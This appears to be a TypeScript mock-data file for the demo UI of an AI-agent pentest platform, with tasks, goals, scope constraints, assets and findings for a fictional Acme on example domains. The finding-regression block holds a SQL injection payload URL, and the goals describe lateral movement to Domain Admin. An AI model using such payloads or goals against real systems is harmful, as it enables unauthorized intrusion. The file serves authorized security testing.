// Rich mock dataset for the Vercel demo (NEXT_PUBLIC_MOCK=1). Shapes track the
// current backend contract in lib/api.ts + lib/types.ts. All data is static and
// self-consistent (one company "Acme", a few tasks, findings, exploration graph,
// sessions/activity, traffic, agents, etc.) so every page looks populated.


// ── mock 数据按界面语言出（README/演示截图口径）──────────────────────────────
// locale 来源 = ui_locale cookie（boot 脚本在应用脚本前已写入）。
type Locale5 = readonly [zh: string, en: string, ru: string, ja: string, ko: string];
function mockLocale(): string {
  if (typeof document === "undefined") return "zh-CN";
  const m = document.cookie.match(/(?:^|; )(?:ui_locale|pojun_locale)=([^;]*)/); // rename-compat: 改名前写入的 cookie
  return m ? decodeURIComponent(m[1]) : "zh-CN";
}
function L(...v: Locale5): string {
  const loc = mockLocale();
  if (loc === "en") return v[1];
  if (loc === "ru") return v[2];
  if (loc === "ja") return v[3];
  if (loc === "ko") return v[4];
  return v[0];
}

import type {
  Activity,
  Agent,
  AgentDetail,
  AgentLLMRoute,
  Asset,
  Audit,
  Company,
  Conversation,
  ConvTokenSummary,
  DailyTokenBucket,
  Edge,
  Finding,
  FindingAsset,
  FindingRegression,
  InterceptApprovalRow,
  InterceptAudit,
  InterceptPending,
  InterceptRule,
  LLMPoolStatus,
  LLMPreset,
  LLMProfile,
  LLMRouteProfile,
  LLMTask,
  MCPServer,
  MCPTool,
  MissingSkill,
  ProgramProfile,
  PromptVar,
  PromptVersion,
  SessionTokenUsage,
  Settings,
  SkillCall,
  SkillItem,
  Stats,
  Task,
  TaskCategory,
  TaskConstraint,
  TaskEgressResponse,
  TaskGoal,
  TaskNode,
  TaskTemplate,
  TokenTotal,
  TokenUsage,
  Tool,
  TrafficDetail,
  TrafficHost,
  TrafficResp,
  VulnIntelStatus,
} from "@/lib/types";

// 演示数据统一平移到「最近」：fixture 用可读的固定日期书写，导出时整体加偏移，
// 这样仪表盘趋势、任务列表的活跃时间在 demo 里不会显示成几个月前。
const MOCK_TIME_SHIFT_DAYS = 121;
const MOCK_TIME_SHIFT_SECONDS = MOCK_TIME_SHIFT_DAYS * 86400;
const T = (iso: string) => {
  const d = new Date(iso);
  d.setUTCDate(d.getUTCDate() + MOCK_TIME_SHIFT_DAYS);
  return d.toISOString();
};

// ── Tasks ──────────────────────────────────────────────────────────────────
export const ACTIVE_TASK = "t-acme-web";

export const tasks: Task[] = [
  {
    id: "t-acme-web",
    category_id: 1,
    category_name: L("外部评估","External assessment","Внешняя оценка","外部評価","외부 평가"),
    description: L("Acme 官网与后台外部渗透（acme.example）","Acme web & admin external pentest (acme.example)","Внешний пентест сайта и админки Acme (acme.example)","Acme ウェブ&管理画面外部ペネトレーション（acme.example）","Acme 웹·관리자 외부 침투 테스트(acme.example)"),
    goal: L("拿到 acme.example 后台管理权限，确认可读取用户敏感数据。","Obtain admin access on acme.example and confirm ability to read user-sensitive data.","Получить доступ к админке acme.example и подтвердить чтение чувствительных данных пользователей.","acme.example の管理権限を取得し、ユーザー機微データの読み取り可否を確認する。","acme.example 관리자 권한을 획득하고 사용자 민감 데이터 읽기 가능 여부를 확인한다."),
    status: "running",
    created_at: T("2026-07-24T09:12:00Z"),
    created_unix: 1785489120,
    last_activity: T("2026-07-26T03:58:22Z"),
    last_activity_unix: 1785643102,
    paused: false,
    active: true,
    in_flight: 3,
    findings: { critical: 1, high: 2, medium: 1, low: 0 },
    stalled: false,
    goals_total: 5,
    goals_met: 3,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 1284500, output_tokens: 96320, cache_read_tokens: 890400, cache_write_tokens: 132000 },
  },
  {
    id: "t-acme-api",
    category_id: 2,
    category_name: L("API 专项","API focus","API-специализация","API 特化","API 전문"),
    description: L("api.acme.example 越权与注入测试","api.acme.example IDOR & injection testing","Тесты IDOR и инъекций api.acme.example","api.acme.example 越権（IDOR）とインジェクション検査","api.acme.example IDOR·인젝션 테스트"),
    goal: L("评估 api.acme.example 订单/用户接口的越权(IDOR)与注入风险。","Assess IDOR and injection risks in api.acme.example order/user endpoints.","Оценить риски IDOR и инъекций в эндпоинтах заказов и пользователей api.acme.example.","api.acme.example の注文・ユーザーAPIのIDOR・インジェクションリスクを評価する。","api.acme.example 주문·사용자 API의 IDOR·인젝션 위험을 평가한다."),
    status: "running",
    created_at: T("2026-07-25T14:05:00Z"),
    created_unix: 1785592500,
    last_activity: T("2026-07-26T03:40:10Z"),
    last_activity_unix: 1785642010,
    paused: false,
    active: false,
    in_flight: 2,
    findings: { critical: 0, high: 1, medium: 1, low: 0 },
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "exploring",
    llm_profile_id: 1,
    llm_profile_ids: [1, 2],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web"],
    tokens: { input_tokens: 642300, output_tokens: 51200, cache_read_tokens: 401000, cache_write_tokens: 60000 },
  },
  {
    id: "t-shop-pay",
    category_id: 2,
    category_name: L("API 专项","API focus","API-специализация","API 特化","API 전문"),
    description: L("shop.acme.example 支付与订单链路","shop.acme.example payment & order flow","Платёжный и заказной контур shop.acme.example","shop.acme.example 決済・注文フロー","shop.acme.example 결제·주문 플로우"),
    goal: L("评估支付与订单接口的越权、金额篡改与竞态风险。","Assess IDOR, amount tampering and race-condition risks in payment/order APIs.","Оценить IDOR, подмену сумм и race-condition в платёжных API.","決済・注文APIの越権・金額改竄・競合状態リスクを評価する。","결제·주문 API의 IDOR·금액 변조·경쟁 상태 위험을 평가한다."),
    status: "paused",
    created_at: T("2026-07-22T08:30:00Z"),
    created_unix: 1785313800,
    last_activity: T("2026-07-23T18:40:10Z"),
    last_activity_unix: 1785436810,
    paused: true,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 4,
    goals_met: 1,
    engine_mode: "paused",
    llm_profile_id: 2,
    llm_profile_ids: [2, 1],
    active_llm_profile_id: 2,
    llm_failover_state: "ready",
    source_task_ids: ["t-acme-web", "t-acme-api"],
    tokens: { input_tokens: 233000, output_tokens: 18700, cache_read_tokens: 120000, cache_write_tokens: 22000 },
  },
  {
    id: "t-vpn-edge",
    category_id: 1,
    category_name: L("外部评估","External assessment","Внешняя оценка","外部評価","외부 평가"),
    description: L("对外暴露面侦察（VPN / 边界服务）","External exposure recon (VPN / edge services)","Разведка внешней поверхности (VPN и граничные сервисы)","外部露出面の偵察（VPN・エッジサービス）","외부 노출면 정찰(VPN·경계 서비스)"),
    goal: L("识别 acme.example 对外暴露的可利用边界服务。","Identify exploitable edge services exposed by acme.example.","Выявить эксплуатируемые граничные сервисы acme.example.","acme.example の公開境界サービスの悪用可能性を特定する。","acme.example의 공개 경계 서비스 악용 가능성을 식별한다."),
    status: "done",
    created_at: T("2026-07-18T08:00:00Z"),
    created_unix: 1784966400,
    completed_at: T("2026-07-20T22:11:00Z"),
    completed_unix: 1785190260,
    last_activity: T("2026-07-20T22:11:00Z"),
    last_activity_unix: 1785190260,
    paused: false,
    active: false,
    in_flight: 0,
    stalled: false,
    goals_total: 3,
    goals_met: 3,
    engine_mode: "idle",
    llm_profile_id: 1,
    llm_profile_ids: [1],
    active_llm_profile_id: 1,
    llm_failover_state: "ready",
    source_task_ids: [],
    tokens: { input_tokens: 512000, output_tokens: 40100, cache_read_tokens: 300000, cache_write_tokens: 41000 },
  },
];

// created_unix / last_activity_unix 是手写常量，跟着同一偏移走；否则仪表盘的
// 「x 小时前」会按原始 7 月时间算，demo 里出现负数或几个月前。
for (const task of tasks) {
  if (task.created_unix) task.created_unix += MOCK_TIME_SHIFT_SECONDS;
  if (task.completed_unix) task.completed_unix += MOCK_TIME_SHIFT_SECONDS;
  if (task.last_activity_unix) task.last_activity_unix += MOCK_TIME_SHIFT_SECONDS;
}

export const taskCategories: TaskCategory[] = [
  {
    id: 1,
    name: L("外部评估","External assessment","Внешняя оценка","外部評価","외부 평가"),
    task_count: 2,
    created_at: T("2026-07-18T08:00:00Z"),
    updated_at: T("2026-07-25T08:00:00Z"),
  },
  {
    id: 2,
    name: L("API 专项","API focus","API-специализация","API 特化","API 전문"),
    task_count: 2,
    created_at: T("2026-07-19T08:00:00Z"),
    updated_at: T("2026-07-24T08:00:00Z"),
  },
];

export const taskTemplates: TaskTemplate[] = [
  {
    id: 1,
    name: L("外部 Web 渗透","External web pentest","Внешний веб-пентест","外部 Web ペネトレ","외부 웹 침투"),
    description: L("对目标互联网暴露面开展黑盒渗透测试，覆盖站点、接口和常见管理入口。","Black-box pentest of the target's internet-facing surface: sites, APIs and common admin entries.","Чёрный ящик по интернет-поверхности цели: сайты, API и типовые админ-входы.","対象のインターネット露出面へのブラックボックステスト。サイト・API・一般的な管理入口を Coverage。","대상 인터넷 노출면 블랙박스 침투 테스트. 사이트·API·일반 관리 입구 커버."),
    goal: L("识别并验证可造成未授权访问、敏感数据泄露或服务器失陷的安全问题。","Identify and verify security issues enabling unauthorized access, sensitive-data disclosure or server compromise.","Выявить и подтвердить проблемы, ведущие к несанкционированному доступу, утечке данных или компрометации сервера.","未認可アクセス・機微データ漏洩・サーバー乗っ取りにつながる問題を特定・検証。","무단 접근·민감 데이터 유출·서버 장악으로 이어지는 보안 문제 식별·검증."),
    created_at: T("2026-07-20T08:00:00Z"),
    updated_at: T("2026-07-25T08:00:00Z"),
  },
  {
    id: 2,
    name: L("API 越权专项","API authorization deep-dive","Специализация по API-авторизации","API 越権特化","API 권한 전문"),
    description: L("围绕目标 API 的身份认证、对象级授权和角色边界开展专项测试。","Focused testing of the target API's authentication, object-level authorization and role boundaries.","Целенаправленные тесты аутентификации API, объектной авторизации и границ ролей.","対象 API の認証・オブジェクトレベル認可・ロール境界の特化テスト。","대상 API의 인증·오브젝트 수준 권한·역할 경계 전문 테스트."),
    goal: L("确认是否存在 IDOR、水平越权、垂直越权及批量数据访问风险。","Confirm IDOR, horizontal/vertical authorization flaws and bulk data access risks.","Подтвердить IDOR, горизонтальные/вертикальные ошибки авторизации и риски массового доступа.","IDOR・水平越権・垂直越権・大量データアクセスリスクの有無を確認。","IDOR·수평/수직 권한 결함·대량 데이터 접근 위험 확인."),
    created_at: T("2026-07-19T08:00:00Z"),
    updated_at: T("2026-07-24T08:00:00Z"),
  },
];

export const getTask = (id: string) => tasks.find((t) => t.id === id);

// ── 任务总览：目标 / 操作约束（只读演示）────────────────────────────────────
export const taskGoalsByTask: Record<string, TaskGoal[]> = {
  "t-acme-web": [
    {
      id: "g1",
      text: L("获取 acme.example 后台管理权限，并能访问用户管理页","Obtain admin access on acme.example including the user management page","Доступ к админке acme.example, включая страницу управления пользователями","acme.example の管理権限とユーザー管理画面へのアクセス","acme.example 관리자 권한 및 사용자 관리 페이지 접근"),
      vulnclass: "Weak Credentials",
      state: "met",
      origin: "goals",
      ts: T("2026-07-24T09:13:00Z"),
    },
    {
      id: "g3",
      text: L("从外网突破 DMZ，建立可复用的内网立足点","Break through the DMZ and establish a reusable internal foothold","Пробить DMZ и создать многоразовый внутренний плацдарм","DMZ を突破し再利用可能な足がかりを築く","DMZ 돌파 후 재사용 가능한 내부 거점 확보"),
      vulnclass: "Remote Code Execution",
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T14:10:00Z"),
    },
    {
      id: "g4",
      text: L("内网横向至 DC01，证明可获得域管理员权限","Move laterally to DC01 and prove Domain Admin is obtainable","Смещение к DC01 и доказательство получения Domain Admin","DC01 へ横展し Domain Admin 取得を証明","DC01로 횡이동해 Domain Admin 획득 입증"),
      vulnclass: "Domain Compromise",
      state: "met",
      origin: "goals",
      ts: T("2026-07-25T20:00:00Z"),
    },
    {
      id: "g2",
      text: L("读取 3 名非当前账号用户的订单敏感字段作为影响证明","Read order-sensitive fields of 3 other users as impact proof","Прочесть чувствительные поля заказов 3 чужих пользователей как доказательство","他ユーザー3名の注文機微フィールドを影響証明として読む","타 사용자 3명의 주문 민감 필드를 영향 증명으로 읽기"),
      vulnclass: "IDOR",
      state: "open",
      origin: "goals",
      ts: T("2026-07-26T03:30:00Z"),
    },
    {
      id: "g5",
      text: L("完成影响面分级与修复建议，生成可交付报告","Grade the impact, write remediation advice and produce the deliverable report","Оценить воздействие, дать рекомендации и собрать отчёт","影響度の grading と修正提案を行い成果物レポートを生成","영향 등급·수정 권고를 마무리하고 납품 보고서 생성"),
      state: "open",
      origin: "goals",
      ts: T("2026-07-26T03:45:00Z"),
    },
  ],
};

export const taskConstraintsByTask: Record<string, TaskConstraint[]> = {
  "t-acme-web": [
    {
      id: "c1",
      kind: "allow",
      text: L("仅测试 acme.example、api.acme.example、admin.acme.example 及其子域","Only test acme.example, api.acme.example, admin.acme.example and their subdomains","Тестировать только acme.example и её поддомены","acme.example とそのサブドメのみテスト対象","acme.example·api·admin 및 하위 도메인만 테스트"),
      origin: "operator",
      ts: T("2026-07-24T09:14:00Z"),
    },
    {
      id: "c2",
      kind: "deny",
      text: L("禁止向 pay.acme.example 发送任何请求（支付生产域）","No requests to pay.acme.example (production payment domain)","Никаких запросов к pay.acme.example (прод-домен оплат)","pay.acme.example への送信禁止（決済本番ドメイン）","pay.acme.example 요청 금지(결제 운영 도메인)"),
      origin: "operator",
      ts: T("2026-07-24T09:14:00Z"),
    },
    {
      id: "c3",
      kind: "deny",
      text: L("登录面口令尝试不超过 5 组，禁止大字典爆破","At most 5 credential attempts on login forms; no dictionary brute-force","Не более 5 попыток пароля на форме входа; без словарного брутфорса","ログイン試行は5組まで。大型辞書攻撃は禁止","로그인 시도 5세트 이하, 대형 사전 무차별 금지"),
      origin: "operator",
      ts: T("2026-07-24T09:15:00Z"),
    },
    {
      id: "c4",
      kind: "deny",
      text: L("上传仅验证能力边界，不落地 webshell、不写持久化后门","Uploads only prove the capability boundary: no webshell, no persistence backdoor","Загрузка — только проверка границы возможностей: без webshell и бэкдоров","アップロードは能力境界の検証のみ。WebShell 設置・永続バックドラー禁止","업로드는 능력 경계 검증만. 웹셸 설치·영속 백도어 금지"),
      origin: "operator",
      ts: T("2026-07-24T09:15:00Z"),
    },
    {
      id: "c5",
      kind: "allow",
      text: L("允许用两个自有测试账号做水平越权对照","Two own test accounts may be used for horizontal authorization comparison","Разрешены две собственные тестовые УЗ для сравнения горизонтальной авторизации","自前テストアカウント2つで水平越権の比較を許可","보유 테스트 계정 2개로 수평 권한 비교 허용"),
      origin: "operator",
      ts: T("2026-07-25T10:20:00Z"),
    },
  ],
};

// ── SRC 任务级 Program Profile（v0.4.112）──────────────────────────────────
export const programProfilesByTask: Record<string, ProgramProfile> = {
  "t-acme-web": {
    platform: "hackerone",
    handle: "acme-demo-vdp",
    scope: ["www.acme.example", "api.acme.example", "admin.acme.example"],
    excluded: ["pay.acme.example", "*.internal.acme.example"],
    scanners_allowed: ["nuclei", "httpx", "ffuf"],
    allow_race: false,
    dry_run: false,
    rps: 3.5,
    allowed_hosts: ["www.acme.example", "api.acme.example", "admin.acme.example"],
    denied_hosts: ["pay.acme.example"],
    window_start: "09:00",
    window_end: "19:00",
    timezone: "UTC",
    max_concurrent: 4,
  },
};

// ── 任务出口回执（issue #39，只读快照）─────────────────────────────────────
const mockCapturedAt = T("2026-07-26T03:57:00Z");
const mockWorkerEgress = {
  kind: "recording_proxy" as const,
  scheme: "http",
  host: "127.0.0.1",
  port: "8788",
  address: "http://127.0.0.1:8788",
  has_auth: false,
  parse_ok: true,
};

export const taskEgressByTask: Record<string, TaskEgressResponse> = {
  "t-acme-web": {
    task_id: "t-acme-web",
    built: true,
    compatible: true,
    schema_version: 1,
    snapshot: {
      schema_version: 1,
      source: "task_agent_bundle",
      captured_at: mockCapturedAt,
      build_version: "v0.4.138",
      capture: {
        enabled: true,
        injected: true,
        effective: true,
        ca_present: true,
        note: L("记录代理正在监听；HTTPS 通过平台 CA 解密后逐请求留痕。","The recording proxy is listening; HTTPS is decrypted via the platform CA and logged request-by-request.","Записывающий прокси слушает; HTTPS расшифровывается через CA платформы и пишется по-запросно.","記録プロキシが待受中。HTTPS はプラットフォーム CA で復号しリクエスト単位で記録。","기록 프록시가 수신 중. HTTPS는 플랫폼 CA로 복호화해 요청 단위 기록."),
      },
      strict_egress: false,
      pool: { configured: true, available: 3, strategy: "round_robin" },
      upstream: {
        kind: "proxy_pool",
        scheme: "http",
        host: "egress-gw.acme-lab.test",
        port: "3128",
        address: "http://egress-gw.acme-lab.test:3128",
        has_auth: false,
        parse_ok: true,
        note: L("记录代理的上游策略；不表示真实公网出口 IP。","The recording proxy's upstream policy; it does not represent the real public egress IP.","Стратегия upstream записывающего прокси; не представляет реальный публичный IP выхода.","記録プロキシの上流ポリシー。実際の公網出口 IP を表すものではありません。","기록 프록시의 업스트림 정책. 실제 공개 출구 IP를 나타내지 않습니다."),
      },
      egress: mockWorkerEgress,
      roles: [
        { ...mockWorkerEgress, role: "worker" },
        { ...mockWorkerEgress, role: "planner" },
        { ...mockWorkerEgress, role: "mainagent" },
      ],
      roles_uniform: true,
      observed: {
        known: false,
        reason: L("构建期只记录声明与注入结果，不探测真实公网出口 IP。","At build time only declarations and injected results are recorded; the real public egress IP is not probed.","При сборке записываются только декларации и результат инъекции; реальный публичный IP не проверяется.","構築時に記録するのは宣言と注入結果のみ。実際の公網出口 IP は探査しません。","빌드 시 선언과 주입 결과만 기록. 실제 공개 출구 IP는 탐지하지 않습니다."),
      },
      platform_surfaces: {
        surfaces: [
          {
            id: "bash",
            scope: "shell",
            egress: "live_proxy_addr",
            note: L("Bash 子进程继承 HTTP(S)_PROXY；每次调用按当前设置实时解析。","Bash subprocesses inherit HTTP(S)_PROXY; each call resolves against the current settings in real time.","Дочерние процессы Bash наследуют HTTP(S)_PROXY; каждый вызов разрешается по текущим настройкам.","Bash 子プロセスは HTTP(S)_PROXY を継承。呼び出しごとに現在の設定で解決。","Bash 하위 프로세스는 HTTP(S)_PROXY 상속. 호출마다 현재 설정으로 실시간 해석."),
          },
          {
            id: "mcp:playwright",
            scope: "external",
            egress: "live_proxy_addr",
            note: L("MCP server 由 SDK 启动，出口由进程环境与 server 自身配置决定。","MCP servers are started by the SDK; egress is decided by the process environment and the server's own config.","MCP-серверы запускает SDK; канал определяется окружением процесса и конфигом сервера.","MCP サーバーは SDK が起動。出口はプロセス環境とサーバー自身の設定で決まります。","MCP 서버는 SDK가 기동. 출구는 프로세스 환경과 서버 자체 설정이 결정."),
          },
        ],
        note: L("旁路执行面没有统一的请求入口，回执只声明解析方式，不保证实际出口。","Bypass execution surfaces have no unified request entry; the receipt only declares how egress is resolved, without guaranteeing the actual exit.","У обходных поверхностей нет единого входа запросов; квитанция лишь декларирует способ разрешения, не гарантируя фактический выход.","バイパス実行面に統一されたリクエスト入口はなく、受領書は解決方式の宣言のみで実際の出口を保証しません。","우회 실행면에는 통합 요청 입구가 없어 영수증은 해석 방식만 선언하며 실제 출구를 보장하지 않습니다."),
      },
      ua: {
        task_level_override: "none",
        observation: "declaration_only",
        note: L("UA 为构建时声明；工具自带 UA 与浏览器真实 UA 可能不同。","UA is declared at build time; tool-native UAs and the browser's real UA may differ.","UA декларируется при сборке; UA инструментов и реальный UA браузера могут отличаться.","UA は構築時の宣言。ツール固有 UA とブラウザの実 UA は異なる場合があります。","UA는 빌드 시 선언. 도구 고유 UA와 브라우저 실제 UA는 다를 수 있습니다."),
        surfaces: [
          {
            id: "http_request",
            scope: "native",
            class: "platform_fixed",
            value:
              "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            note: L("原生 HTTP 执行器默认 UA，可按任务覆盖。","Default UA of the native HTTP executor; overridable per task.","UA по умолчанию нативного HTTP-исполнителя; переопределяется на задачу.","ネイティブ HTTP 実行器の既定 UA。タスク単位で上書き可能。","네이티브 HTTP 실행기 기본 UA. 작업 단위로 재정의 가능."),
          },
          {
            id: "bash",
            scope: "shell",
            class: "runtime_default",
            note: L("curl / wget 等使用工具自身默认 UA。","curl / wget etc. use the tools' own default UA.","curl / wget и т.п. используют собственный UA инструментов.","curl / wget などはツール固有の既定 UA を使用。","curl / wget 등은 도구 자체 기본 UA 사용."),
          },
          {
            id: "mcp:playwright",
            scope: "external",
            class: "tool_own",
            value: "Playwright/1.52 (Chromium 131)",
            note: L("浏览器真实 UA 由 Playwright 与 browser context 决定。","The browser's real UA is decided by Playwright and the browser context.","Реальный UA браузера определяется Playwright и контекстом браузера.","ブラウザの実 UA は Playwright と browser context が決定。","브라우저 실제 UA는 Playwright와 browser context가 결정."),
          },
        ],
      },
    },
  },
};

// ── 确定性回归检查（v0.4.119）─────────────────────────────────────────────
export const findingRegressions: Record<string, FindingRegression> = {
  "f-1": {
    id: "reg-1",
    finding_id: "f-1",
    task_id: "t-acme-web",
    vulnclass: "SQL Injection",
    baseline_traffic_id: "x-1",
    proof_traffic_id: "x-2",
    method: "GET",
    url: "https://www.acme.example/search?q=1%27%20AND%201%3DCONVERT(int%2C%40%40version)--",
    assertion: "token",
    expected_status: 200,
    token: "Microsoft SQL Server",
    created_at: T("2026-07-26T01:20:00Z"),
    last_checked_at: T("2026-07-26T02:05:00Z"),
    last_verdict: "pass",
    last_note: "回放命中响应 token「Microsoft SQL Server」，HTTP 200。",
  },
  "f-2": {
    id: "reg-2",
    finding_id: "f-2",
    task_id: "t-acme-api",
    vulnclass: "IDOR",
    baseline_traffic_id: "x-8",
    proof_traffic_id: "x-9",
    method: "GET",
    url: "https://api.acme.example/v1/orders?id=1002",
    assertion: "diff",
    expected_status: 200,
    created_at: T("2026-07-26T02:44:00Z"),
    last_checked_at: T("2026-07-26T03:10:00Z"),
    last_verdict: "pass",
    last_note: "回放响应与 proof 快照的结构化差异仍存在（跨用户订单字段）。",
  },
};

const grandTotal: TokenTotal = tasks.reduce(
  (a, t) => ({
    input_tokens: a.input_tokens + (t.tokens?.input_tokens ?? 0),
    output_tokens: a.output_tokens + (t.tokens?.output_tokens ?? 0),
    cache_read_tokens: a.cache_read_tokens + (t.tokens?.cache_read_tokens ?? 0),
    cache_write_tokens: a.cache_write_tokens + (t.tokens?.cache_write_tokens ?? 0),
  }),
  { input_tokens: 0, output_tokens: 0, cache_read_tokens: 0, cache_write_tokens: 0 },
);

// ── Stats ──────────────────────────────────────────────────────────────────
export function stats(
  taskId?: string,
  state: { tasks?: readonly Task[]; findings?: readonly Finding[]; activeTask?: string } = {},
): Stats & { active_task?: unknown } {
  const taskList = state.tasks ?? tasks;
  const findingList = state.findings ?? findings;
  const base: Stats = {
    assets: assets.length,
    engine_mode: "exploring",
    llm_configured: true,
    roe_enabled: true,
    findings_confirmed: findingList.filter((f) => f.severity !== "low").length,
  };
  const selectedTaskID = taskId ?? state.activeTask ?? ACTIVE_TASK;
  const t = taskList.find((item) => item.id === selectedTaskID);
  if (!t) return base;
  return {
    ...base,
    engine_mode: t.engine_mode ?? "idle",
    findings_confirmed: findingList.filter((f) => f.task_id === t.id).length,
    active_task: {
      id: t.id,
      in_flight: t.in_flight,
      goals_total: t.goals_total,
      goals_met: t.goals_met,
      engine_mode: t.engine_mode,
      paused: t.paused,
    },
  };
}

// ── Company + Assets (new unified model) ─────────────────────────────────────
export const companies: Company[] = [
  {
    id: 1,
    name: "Acme Corp",
    logo: "",
    asset_count: 18,
    scope: [
      { id: 1, company_id: 1, kind: "domain", domain: "acme.example", raw: "acme.example", reason: L("主域","Primary domain","Основной домен","メインドメイン","주 도메인") },
      { id: 2, company_id: 1, kind: "cidr", net: "203.0.113.0/24", raw: "203.0.113.0/24" },
      { id: 3, company_id: 1, kind: "ip", net: "198.51.100.20", raw: "198.51.100.20" },
    ],
  },
];

export const assets: Asset[] = [
  {
    id: 1,
    type: "root_domain",
    company_id: 1,
    task_ids: [1],
    domain: "acme.example",
    root_domain: "acme.example",
    icp: "京ICP备2021xxxx号",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-07-26T02:00:00Z"),
  },
  {
    id: 2,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "www.acme.example",
    root_domain: "acme.example",
    record_type: "CNAME",
    record_value: "acme.example",
    last_seen: T("2026-07-26T02:01:00Z"),
  },
  {
    id: 3,
    type: "subdomain",
    company_id: 1,
    task_ids: [2],
    domain: "api.acme.example",
    root_domain: "acme.example",
    record_type: "A",
    record_value: ["203.0.113.11"],
    last_seen: T("2026-07-26T02:02:00Z"),
  },
  {
    id: 4,
    type: "subdomain",
    company_id: 1,
    task_ids: [3],
    domain: "shop.acme.example",
    root_domain: "acme.example",
    record_type: "A",
    record_value: ["203.0.113.12"],
    last_seen: T("2026-07-26T02:03:00Z"),
  },
  {
    id: 5,
    type: "subdomain",
    company_id: 1,
    task_ids: [4],
    domain: "vpn.acme.example",
    root_domain: "acme.example",
    record_type: "A",
    record_value: ["198.51.100.20"],
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 6,
    type: "subdomain",
    company_id: 1,
    task_ids: [1],
    domain: "admin.acme.example",
    root_domain: "acme.example",
    record_type: "A",
    record_value: ["203.0.113.10"],
    last_seen: T("2026-07-26T02:04:00Z"),
  },
  {
    id: 7,
    type: "ip",
    company_id: 1,
    task_ids: [1, 2],
    ip: "203.0.113.10",
    c_segment: "203.0.113.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 443, service: "https" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-07-26T02:05:00Z"),
  },
  {
    id: 8,
    type: "ip",
    company_id: 1,
    task_ids: [2],
    ip: "203.0.113.11",
    c_segment: "203.0.113.0",
    open_ports: [{ port: 443, service: "https" }],
    last_seen: T("2026-07-26T02:06:00Z"),
  },
  {
    id: 9,
    type: "ip",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    c_segment: "198.51.100.0",
    open_ports: [
      { port: 443, service: "https" },
      { port: 500, service: " isakmp" },
    ],
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 10,
    type: "service",
    company_id: 1,
    task_ids: [1],
    ip: "203.0.113.10",
    port: 443,
    service_type: "https",
    service_name: "nginx/1.24.0",
    last_seen: T("2026-07-26T02:07:00Z"),
  },
  {
    id: 11,
    type: "service",
    company_id: 1,
    task_ids: [4],
    ip: "198.51.100.20",
    port: 22,
    service_type: "ssh",
    service_name: "OpenSSH 8.9p1",
    last_seen: T("2026-07-20T02:00:00Z"),
  },
  {
    id: 12,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.example",
    app_name: L("Acme 官网","Acme corporate site","Сайт Acme","Acme 公式サイト","Acme 공식 사이트"),
    category: "corp",
    status_code: 200,
    content_length: 48213,
    page_title: L("Acme Corp — 企业官网","Acme Corp — corporate site","Acme Corp — корпоративный сайт","Acme Corp — 企業サイト","Acme Corp - 기업 사이트"),
    technologies: ["Nginx", "React", "Cloudflare"],
    favicon_mmh3: "-1580860059",
    last_seen: T("2026-07-26T02:08:00Z"),
  },
  {
    id: 13,
    type: "app",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.example",
    app_name: L("后台管理","Admin panel","Админ-панель","管理画面","관리자"),
    category: "admin",
    status_code: 200,
    content_length: 12044,
    page_title: L("Acme Admin 登录","Acme Admin Sign-in","Вход Acme Admin","Acme Admin ログイン","Acme Admin 로그인"),
    technologies: ["Nginx", "Vue", "Element-UI"],
    last_seen: T("2026-07-26T02:09:00Z"),
  },
  {
    id: 14,
    type: "app",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.example",
    app_name: "REST API",
    category: "api",
    status_code: 401,
    content_length: 45,
    page_title: "",
    technologies: ["Kong", "Node.js"],
    last_seen: T("2026-07-26T02:10:00Z"),
  },
  {
    id: 15,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.example/v1/orders",
    method: "GET",
    status_code: 200,
    params: [
      { name: "id", in: "query" },
      { name: "page", in: "query" },
    ],
    last_seen: T("2026-07-26T02:11:00Z"),
  },
  {
    id: 16,
    type: "endpoint",
    company_id: 1,
    task_ids: [2],
    url: "https://api.acme.example/v1/users/me",
    method: "GET",
    status_code: 200,
    last_seen: T("2026-07-26T02:12:00Z"),
  },
  {
    id: 17,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://admin.acme.example/login",
    method: "POST",
    status_code: 200,
    params: [{ name: "username" }, { name: "password" }],
    last_seen: T("2026-07-26T02:13:00Z"),
  },
  {
    id: 18,
    type: "endpoint",
    company_id: 1,
    task_ids: [1],
    url: "https://www.acme.example/search",
    method: "GET",
    status_code: 200,
    params: [{ name: "q", in: "query" }],
    last_seen: T("2026-07-26T02:14:00Z"),
  },
  // 内网资产（DMZ→内网横向发现）
  {
    id: 19,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.0.20.15",
    c_segment: "10.0.20.0",
    open_ports: [
      { port: 80, service: "http" },
      { port: 22, service: "ssh" },
    ],
    last_seen: T("2026-07-25T15:40:00Z"),
  },
  {
    id: 20,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.10",
    c_segment: "10.10.10.0",
    open_ports: [
      { port: 88, service: "kerberos" },
      { port: 389, service: "ldap" },
      { port: 445, service: "smb" },
    ],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 21,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.5",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 445, service: "smb" }],
    last_seen: T("2026-07-25T21:00:00Z"),
  },
  {
    id: 22,
    type: "ip",
    company_id: 1,
    task_ids: [1],
    ip: "10.10.10.20",
    c_segment: "10.10.10.0",
    open_ports: [{ port: 8080, service: "http-proxy" }],
